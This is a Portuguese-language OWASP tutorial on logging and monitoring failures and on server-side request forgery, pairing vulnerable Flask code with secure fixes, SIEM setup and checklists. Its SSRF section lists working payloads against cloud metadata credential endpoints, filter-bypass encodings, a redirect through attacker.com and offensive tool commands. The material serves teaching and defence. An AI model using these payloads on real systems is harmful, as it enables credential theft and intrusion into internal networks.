# 📊 A09 - Falhas de Monitoramento e Registro (Security Logging & Monitoring Failures)

## 📖 Teoria (20%)

Sem logging adequado, ataques passam despercebidos. O tempo médio para detectar uma brecha é de **207 dias** — na maioria por terceiros, não pela própria organização.

---

## 💻 Prática (80%)

### 🔴 Vulnerável — Sem logging

```python
@app.route("/login", methods=["POST"])
def login():
    user = authenticate(request.form["username"], request.form["password"])
    if user:
        session["user_id"] = user.id
        return redirect("/dashboard")
    # ❌ Falhas de login não são registradas
    # ❌ IPs de atacantes não são rastreados
    # ❌ Padrões de ataque invisíveis
    return "Inválido", 401
```

### 🟢 Seguro — Logging estruturado e completo

```python
import logging
import json
from datetime import datetime
from flask import request, g

# ✅ Logger estruturado (JSON para facilitar análise)
class SecurityLogger:
    def __init__(self):
        self.logger = logging.getLogger("security")
        handler = logging.FileHandler("/var/log/app/security.log")
        self.logger.addHandler(handler)
        self.logger.setLevel(logging.INFO)
    
    def _log(self, level: str, event: str, **kwargs):
        log_entry = {
            "timestamp": datetime.utcnow().isoformat(),
            "level": level,
            "event": event,
            "ip": request.remote_addr,
            "user_agent": request.headers.get("User-Agent", ""),
            "request_id": getattr(g, "request_id", None),
            **kwargs
        }
        # ✅ Nunca logar dados sensíveis!
        self.logger.info(json.dumps(log_entry))
    
    def auth_success(self, user_id: int):
        self._log("INFO", "AUTH_SUCCESS", user_id=user_id)
    
    def auth_failure(self, username: str, reason: str):
        # ✅ Logar tentativa, mas não a senha!
        self._log("WARNING", "AUTH_FAILURE",
                  username=username, reason=reason)
    
    def access_denied(self, user_id: int, resource: str):
        self._log("WARNING", "ACCESS_DENIED",
                  user_id=user_id, resource=resource)
    
    def suspicious_activity(self, description: str, **kwargs):
        self._log("CRITICAL", "SUSPICIOUS_ACTIVITY",
                  description=description, **kwargs)

security_log = SecurityLogger()

@app.route("/login", methods=["POST"])
def login_with_logging():
    username = request.form["username"]
    password = request.form["password"]
    
    user = authenticate(username, password)
    if user:
        security_log.auth_success(user.id)
        session["user_id"] = user.id
        return redirect("/dashboard")
    
    # ✅ Registrar falha com contexto
    security_log.auth_failure(username, "Invalid credentials")
    return "Inválido", 401
```

---

### 🟢 Detecção de anomalias em tempo real

```python
from collections import defaultdict
from datetime import datetime, timedelta

class AnomalyDetector:
    def __init__(self):
        self.failed_logins = defaultdict(list)
        self.THRESHOLD = 10  # 10 falhas em 5 minutos → alerta
    
    def track_failed_login(self, ip: str):
        now = datetime.utcnow()
        
        # Limpar eventos antigos (> 5 minutos)
        self.failed_logins[ip] = [
            t for t in self.failed_logins[ip]
            if now - t < timedelta(minutes=5)
        ]
        
        self.failed_logins[ip].append(now)
        
        # ✅ Alertar em atividade suspeita
        if len(self.failed_logins[ip]) >= self.THRESHOLD:
            self.alert_brute_force(ip)
    
    def alert_brute_force(self, ip: str):
        # Enviar alerta para Slack/PagerDuty/SIEM
        security_log.suspicious_activity(
            f"Possível brute force detectado",
            source_ip=ip,
            failed_attempts=len(self.failed_logins[ip])
        )
        # Opcional: bloquear IP automaticamente
        self.block_ip(ip)
    
    def block_ip(self, ip: str):
        # Adicionar ao firewall via API
        import subprocess
        subprocess.run(["iptables", "-A", "INPUT", "-s", ip, "-j", "DROP"])
```

---

### 🟢 SIEM — Integração com Elastic Stack

```yaml
# docker-compose.yml — ELK Stack para SIEM básico
version: '3.8'
services:
  elasticsearch:
    image: elasticsearch:8.12.0
    environment:
      - discovery.type=single-node
      - xpack.security.enabled=true
      - ELASTIC_PASSWORD=SenhaForte123
    ports:
      - "9200:9200"
  
  logstash:
    image: logstash:8.12.0
    volumes:
      - ./logstash.conf:/usr/share/logstash/pipeline/logstash.conf
  
  kibana:
    image: kibana:8.12.0
    ports:
      - "5601:5601"
    environment:
      - ELASTICSEARCH_PASSWORD=SenhaForte123
```

```bash
# Queries Kibana para detectar ataques:

# Top IPs com mais falhas de login
GET security-logs/_search
{
  "aggs": {
    "failed_logins_by_ip": {
      "filter": {"term": {"event": "AUTH_FAILURE"}},
      "aggs": {
        "top_ips": {"terms": {"field": "ip", "size": 10}}
      }
    }
  }
}

# Alertas automáticos no Kibana
# Management → Rules → Create Rule → Threshold Rule
# Condição: AUTH_FAILURE count > 10 em 5 minutos → Enviar email/Slack
```

---

### 🛠️ Ferramentas

```bash
# Wazuh — SIEM open source completo
docker pull wazuh/wazuh-manager:4.7.0
# Dashboard: https://localhost:5601

# Graylog — agregação de logs
docker run -d graylog/graylog:5.2

# Splunk Free (500MB/day)
docker pull splunk/splunk:latest

# Fail2Ban — bloquear IPs automaticamente
apt install fail2ban
# /etc/fail2ban/jail.local:
# [myapp]
# enabled = true
# logpath = /var/log/app/security.log
# maxretry = 5
# bantime = 3600
```

---

### ✅ Checklist de Prevenção
- [ ] Logar todas as autenticações (sucesso E falha)
- [ ] Logar acessos negados e erros de autorização
- [ ] Logs em formato estruturado (JSON)
- [ ] NUNCA logar senhas, tokens ou dados sensíveis
- [ ] Alertas automáticos para atividade suspeita
- [ ] Retenção de logs por no mínimo 12 meses
- [ ] Logs em sistema separado (não no mesmo servidor)
- [ ] SIEM configurado com dashboards de segurança

---

---

# 🌐 A10 - Server-Side Request Forgery (SSRF)

## 📖 Teoria (20%)

SSRF ocorre quando a aplicação faz requisições HTTP a um **destino controlado pelo atacante**, permitindo acesso a serviços internos não expostos publicamente.

**Impacto:** Acesso a metadata de cloud (AWS/GCP), serviços internos, SSRF → RCE em alguns cenários.

---

## 💻 Prática (80%)

### 🔴 Vulnerável

```python
import requests
from flask import request

@app.route("/fetch-url")
def fetch_url():
    url = request.args.get("url")
    # ❌ Faz requisição a qualquer URL sem validação
    response = requests.get(url, timeout=5)
    return response.text
```

**Exploração:**
```bash
# Acessar serviços internos (não expostos publicamente)
GET /fetch-url?url=http://localhost:8080/admin
GET /fetch-url?url=http://192.168.1.1/admin       # Router interno
GET /fetch-url?url=http://10.0.0.1:3306           # MySQL interno

# ⚠️ CRÍTICO — Metadata de cloud AWS
GET /fetch-url?url=http://169.254.169.254/latest/meta-data/
GET /fetch-url?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
# Retorna credenciais AWS temporárias → comprometimento total da conta!

# GCP Metadata
GET /fetch-url?url=http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token

# Azure
GET /fetch-url?url=http://169.254.169.254/metadata/instance?api-version=2021-02-01

# Bypass de filtros simples
GET /fetch-url?url=http://[::1]/admin                  # IPv6 localhost
GET /fetch-url?url=http://0x7f000001/admin             # Hex
GET /fetch-url?url=http://2130706433/admin             # Decimal
GET /fetch-url?url=http://127.0.0.1.nip.io/admin      # DNS rebinding

# SSRF via redirecionamento
# Seu servidor em attacker.com redireciona para 169.254.169.254
GET /fetch-url?url=http://attacker.com/redirect-to-metadata
```

### 🟢 Seguro

```python
import ipaddress
import socket
from urllib.parse import urlparse
import requests

ALLOWED_SCHEMES = {"https"}  # Apenas HTTPS, nunca file://, ftp://, etc.
ALLOWED_DOMAINS = {
    "api.trusted-partner.com",
    "cdn.ourcompany.com",
}

# IPs privados e especiais bloqueados
BLOCKED_IP_RANGES = [
    ipaddress.ip_network("10.0.0.0/8"),
    ipaddress.ip_network("172.16.0.0/12"),
    ipaddress.ip_network("192.168.0.0/16"),
    ipaddress.ip_network("127.0.0.0/8"),
    ipaddress.ip_network("169.254.0.0/16"),  # Link-local / Cloud metadata!
    ipaddress.ip_network("::1/128"),           # IPv6 localhost
    ipaddress.ip_network("fc00::/7"),          # IPv6 privado
]

def is_safe_url(url: str) -> bool:
    try:
        parsed = urlparse(url)
        
        # ✅ Verificar scheme
        if parsed.scheme not in ALLOWED_SCHEMES:
            return False
        
        # ✅ Allowlist de domínios (mais restritivo)
        if parsed.hostname not in ALLOWED_DOMAINS:
            return False
        
        # ✅ Resolver DNS e verificar IP resultante
        ip_str = socket.getaddrinfo(parsed.hostname, None)[0][4][0]
        ip = ipaddress.ip_address(ip_str)
        
        for blocked_range in BLOCKED_IP_RANGES:
            if ip in blocked_range:
                return False  # IP privado/interno — bloqueado!
        
        return True
        
    except Exception:
        return False

@app.route("/fetch-url")
def fetch_url_secure():
    url = request.args.get("url", "")
    
    if not is_safe_url(url):
        return jsonify({"error": "URL não permitida"}), 403
    
    try:
        # ✅ Não seguir redirecionamentos (previne bypass via redirect)
        response = requests.get(
            url,
            timeout=5,
            allow_redirects=False,
            headers={"User-Agent": "MeuApp/1.0"}
        )
        
        # ✅ Verificar Content-Type da resposta
        content_type = response.headers.get("content-type", "")
        if "text/html" not in content_type and "application/json" not in content_type:
            return jsonify({"error": "Tipo de conteúdo não permitido"}), 403
        
        return response.text[:10000]  # ✅ Limitar tamanho da resposta
        
    except requests.Timeout:
        return jsonify({"error": "Timeout"}), 504

# ✅ Alternativa ainda mais segura: use uma allowlist de IDs
ALLOWED_RESOURCES = {
    "weather-api": "https://api.openweathermap.org/data/2.5/weather",
    "exchange-rate": "https://api.exchangerate.host/latest",
}

@app.route("/resource/<resource_id>")
def get_resource(resource_id):
    url = ALLOWED_RESOURCES.get(resource_id)
    if not url:
        return jsonify({"error": "Recurso desconhecido"}), 404
    
    response = requests.get(url, timeout=5)
    return response.json()
```

---

### 🛠️ Ferramentas

```bash
# SSRFmap — automação de SSRF
python3 ssrfmap.py -r request.txt -p url -m readfiles

# Gopherus — gerar payloads SSRF
python3 gopherus.py --exploit mysql

# Interactsh — servidor para detectar SSRF out-of-band
interactsh-client
# Use o domínio gerado: http://abc123.oast.fun

# Burp Collaborator — similar ao Interactsh
# Burp Suite Pro → Collaborator → Copy to clipboard

# Nuclei — templates SSRF
nuclei -u http://target.com -t vulnerabilities/ssrf/
```

---

### ✅ Checklist de Prevenção

- [ ] Allowlist de domínios/IPs permitidos (nunca blocklist)
- [ ] Bloquear ranges de IP privados explicitamente
- [ ] Bloquear acesso ao endpoint de metadata de cloud (169.254.169.254)
- [ ] Não seguir redirecionamentos HTTP
- [ ] Segmentar rede — serviços internos inacessíveis do servidor web
- [ ] Implantar IMDSv2 na AWS (requer token de sessão)
- [ ] Limitar tamanho e tipo de resposta de URLs externas
